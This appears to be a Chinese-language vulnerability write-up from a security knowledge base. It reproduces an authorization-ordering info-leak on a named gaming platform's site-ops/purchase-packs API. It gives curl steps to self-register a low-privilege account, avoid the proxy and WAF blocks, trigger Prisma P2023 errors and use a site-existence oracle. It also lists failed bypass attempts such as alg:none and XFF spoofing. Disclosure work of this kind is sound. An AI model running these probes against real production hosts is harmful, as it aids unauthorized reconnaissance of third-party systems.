# Rubyscion/Scion /site-ops/purchase-packs：site-id 头先于 operator 权限 + POST body schema 先于权限

## 结论先行

同一 Fastify + Prisma 后端上的 `site-ops/purchase-packs` 路由，存在两个**前置校验顺序**问题（F-356/F-530 缺陷族的新路由实例）：

| # | 路由 | 缺陷 | 观察 |
|---|---|---|---|
| 1 | `GET /site-ops/purchase-packs` | 请求头 `site-id` 在 operator 权限判定前被直接送进 `prisma.siteConfig.findUnique()` | `500 / 400 / 403` 三态站点存在性 oracle，500 原文回显 ORM 细节 |
| 2 | `POST /site-ops/purchase-packs` | body JSON-schema 校验先于 operator 权限判定 | 空 body 400 逐字回吐必填字段 `slug` |

根因：
- **A. header → ORM 无校验**：`site-id` 头值在 operator 权限判定之前就作为 `where` 传给 `prisma.siteConfig.findUnique()`，非 UUID 值令 Prisma 抛 `P2023`，全局错误处理器把 ORM 调用原文逐字写回 500。
- **B. 存在性分叉**：随机但不存在的合法 UUID → 400 `INVALID_SITE`；真实 siteId → 403 `Invalid permissions`。**500（非法格式）/ 400（合法但不存在）/ 403（存在）= 站点存在性 oracle**。
- **C. body schema 先于 authz**：Fastify JSON-schema 校验在权限检查之前，400 报文逐字回吐受保护接口的必填字段（`slug`，且带 `anyOf` 结构）。

**边界（必须写进报告）**：两条路由都要求 `Authorization`，无 Authorization 一律先 401；补齐合法值后恒为 403，**权限墙未绕过**，未读到任何 purchase-pack / operator 数据。severity=low，定位 improper-authorization-ordering（info-leak）。

## 一、前置条件

1. 一个**自注册的低权限玩家**账号（不要用真实玩家号）。
2. 环境对应的 `Site-Domain` 白名单头：
   - 生产：`Site-Domain: play.peakplay.com`
   - staging：`Site-Domain: player-portal.staging.rubyscion.tech`
   （用错环境的值会落到别的 vhost → 404/403）
3. 网络：`python3 requests(trust_env=False)` 或 `curl --noproxy '*'` 直连。**经平台 mitm 代理访问生产会 403**。
4. 浏览器 UA；请求间隔 ≥1.2s。

## 二、取低权限玩家 Bearer（三步自助）

```bash
API=https://api.production.rubyscion.tech      # staging → https://api.staging.rubyscion.tech
SD='play.peakplay.com'                          # staging → player-portal.staging.rubyscion.tech
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# a) 取 Firebase web apiKey（确认 enabledProviders 含 email）
curl -s --noproxy '*' -A "$UA" -H "Site-Domain: $SD" \
  "$API/player/session/authconfig?userType=player"

# b) Firebase 自助注册拿 idToken
KEY='<FIREBASE_WEB_API_KEY>'
EMAIL="qa$(date +%s)$(openssl rand -hex 2)@example.com"
curl -s --noproxy '*' -A "$UA" -X POST \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"<强口令>\",\"returnSecureToken\":true}"

# c) 建玩家号 + 换玩家 sessionToken
curl -s --noproxy '*' -A "$UA" -X POST "$API/player/account/register" \
  -H "Site-Domain: $SD" -H 'Content-Type: application/json' \
  -d '{"authKey":"<idToken>","name":"QA Tester","attribution":{"raw":{"url":"https://'"$SD"'/","referrer":"","userAgent":"'"$UA"'"}}}'
curl -s --noproxy '*' -A "$UA" -X POST "$API/player/session/open" \
  -H "Site-Domain: $SD" -H 'Content-Type: application/json' \
  -d '{"authenticationMethod":"firebase","firebaseToken":"<idToken>","userType":"player","attribution":{"raw":{"url":"https://'"$SD"'/"}}}'
# → {"sessionToken":"eyJ..."}
```

取 token 的完整变体与排错见同族条目 kb 862 / kb 1003。

## 三、对照组（先跑，否则后面全是误判）

```bash
curl -s -i --noproxy '*' -A "$UA" -H "Site-Domain: $SD" \
  -H "Authorization: Bearer <sessionToken>" "$API/player/account"
# 期望 200，回显本人 id / name
```

## 四、复现：五发判据

统一变量：

```bash
H=(-s -i --noproxy '*' -A "$UA" -H "Site-Domain: $SD")
AU=(-H "Authorization: Bearer <sessionToken>")
RAW='1f21998c-6dbb-44c9-818a-1fd28ecc0125'   # 一个真实 siteId（同族条目已披露）
```

### 判据 1：权限墙基线

```bash
curl "${H[@]}" "${AU[@]}" "$API/site-ops/purchase-packs"
# → 403 {"message":"Invalid permissions","code":"403"}
```

### 判据 2：site-id 头先送 Prisma，P2023 原文回显（主判据）

```bash
curl "${H[@]}" "${AU[@]}" -H 'site-id: abc' "$API/site-ops/purchase-packs"
# → 500
# {"message":"\nInvalid `prisma.siteConfig.findUnique()` invocation:\n\n\nInconsistent column data:
#   Error creating UUID, invalid length: expected length 32 for simple format, found 3","code":"P2023"}
```

泄露内容：ORM 与模型名（`prisma.siteConfig.findUnique`）、查询方法、UUID 解析器内部实现与期望长度。

### 判据 3：站点存在性 oracle（400 vs 403）

```bash
# 格式合法但不存在
curl "${H[@]}" "${AU[@]}" -H 'site-id: 11111111-2222-4333-8444-555555555555' "$API/site-ops/purchase-packs"
# → 400 {"message":"That site does not exist","code":"INVALID_SITE"}

# 真实 siteId
curl "${H[@]}" "${AU[@]}" -H "site-id: $RAW" "$API/site-ops/purchase-packs"
# → 403 {"message":"Invalid permissions","code":"403"}
```

**判定**：`500`（非法格式）/ `400 INVALID_SITE`（合法但不存在）/ `403`（存在）三态可区分，构成任意 UUID 的租户存在性 oracle。

### 判据 4：POST 创建路由 body schema 先于权限，回吐必填字段

```bash
curl "${H[@]}" "${AU[@]}" -X POST "$API/site-ops/purchase-packs" \
  -H 'Content-Type: application/json' -d '{}'
# → 400 {"message":"body must have required property 'slug', body must have required property 'slug',
#          body must match a schema in anyOf","code":"FST_ERR_VALIDATION"}
```

带真实 site-id 重发同一 body → 仍同一 400（说明 body schema 在 site-id 查询与权限判定之前）。生产与 staging 一致。

### 判据 5：鉴权在最前（不是免鉴权面）

```bash
curl "${H[@]}" -X POST "$API/site-ops/purchase-packs" \
  -H 'Content-Type: application/json' -d '{}'
# → 401 {"error":"missing authorization header","message":"missing authorization header","code":"401"}
```

顺序结论：authentication → schema / site-id 查询 → authorization。

### 附加：子路由 params schema

```bash
curl "${H[@]}" "${AU[@]}" "$API/site-ops/purchase-packs/abc"
# → 400 {"message":"params/packId must match format \"uuid\"","code":"FST_ERR_VALIDATION"}

curl "${H[@]}" "$API/site-ops/purchase-packs/abc"        # 无 Authorization
# → 401（该路由 auth 先于 params schema，与 recheck 族不同，别误报成免鉴权）
```

## 五、判定表

| 观察 | 结论 |
|---|---|
| 无 Authorization → 401 `missing authorization header` | 端点受保护，不是免鉴权面（**不要**当未授权漏洞报） |
| 玩家 Bearer、无 site-id → 403 `Invalid permissions` | 权限墙在，未越权 |
| 头 `site-id: abc` → 500 `code=P2023` + `Invalid \`prisma.siteConfig.findUnique()\`` | **header 先于 authz 进 ORM 成立** |
| 头随机合法 UUID → 400 `INVALID_SITE`；真实 siteId → 403 | **站点存在性 oracle 成立** |
| POST body `{}` → 400 `body must have required property 'slug'` ×2 + anyOf | **body schema 先于 authz 成立** |
| 带真实 site-id 重发 POST 仍 400 | 校验顺序在 site 查询之前，非「site 不存在」 |
| 子路由非 UUID → 400 `params/packId must match format "uuid"`；无 auth 时仍 401 | params schema 先于 authz，但 auth 先于 params |
| 直接 404 | Site-Domain 用错环境，或该 build 尚无此路由 |
| 403 + 短 body（awselb） | UA 或出口 IP 被 ALB/WAF 拦，换浏览器 UA / 非 DC 出口 |

## 六、失败常见原因（按出现顺序排）

1. **走代理**：经平台 mitm 代理访问生产 operator 会 403。必须直连（`--noproxy '*'` / `trust_env=False`）。
2. **Site-Domain 混用环境**：prod 值打 staging（或反之）落到别的 vhost → 404/403。
3. **Firebase signUp 失败**：`OPERATION_NOT_ALLOWED` = 该项目禁自助注册；必须用**玩家**项目（operator 项目常 `ADMIN_ONLY_OPERATION`）。
4. **Authorization 用了 idToken 而非 sessionToken**：`/player/session/open` 换出的 `sessionToken` 才被识别。
5. **误把 401 当漏洞**：401 说明鉴权生效，真正观察点在 401 之后的三态。
6. **site-id 直接传真实值**：只会看到 403，容易误判"没命中"；要先用 `abc` 拿 500、再用不存在 UUID 拿 400。

## 七、价值与边界

- 可收集：`siteConfig` 模型名、Prisma 版本行为、UUID 解析细节、真实 siteId 格式、operator 接口必填字段 `slug` 与 schema 结构。
- 不可做：绕过 403 权限墙、读 purchase-pack / operator 列表或数据、切换租户。
- 定位：improper-authorization-ordering（info-leak，low）。

## 八、关联条目

- kb 1007：player-ops recheck / platform-ops site 的同类 site-id→Prisma oracle（不同路由）。
- kb 1077：staging `GET /player-ops/bonus` 的 GET 无 body 路由同型 oracle。
- kb 1074：`player-ops/.../balance/update` 写路由 site-id 头 + body schema 前置。
- kb 1029：`site-ops/geo-rulesets/names` headers schema 先于权限。
- kb 1017：`site-ops/kyc/challenge` 配置路由 schema 前置 + P2023。
- kb 1003 / kb 862 / kb 1076：同族 operator 写路由 body schema 泄露族。
- kb 1004 / kb 1009 / kb 1079（negative）：schema-before-authz / site-id oracle **不能**升级为权限绕过，别再重复尝试伪造 operator 声明、alg:none、原型污染、XFF、X-Operator 等路径。
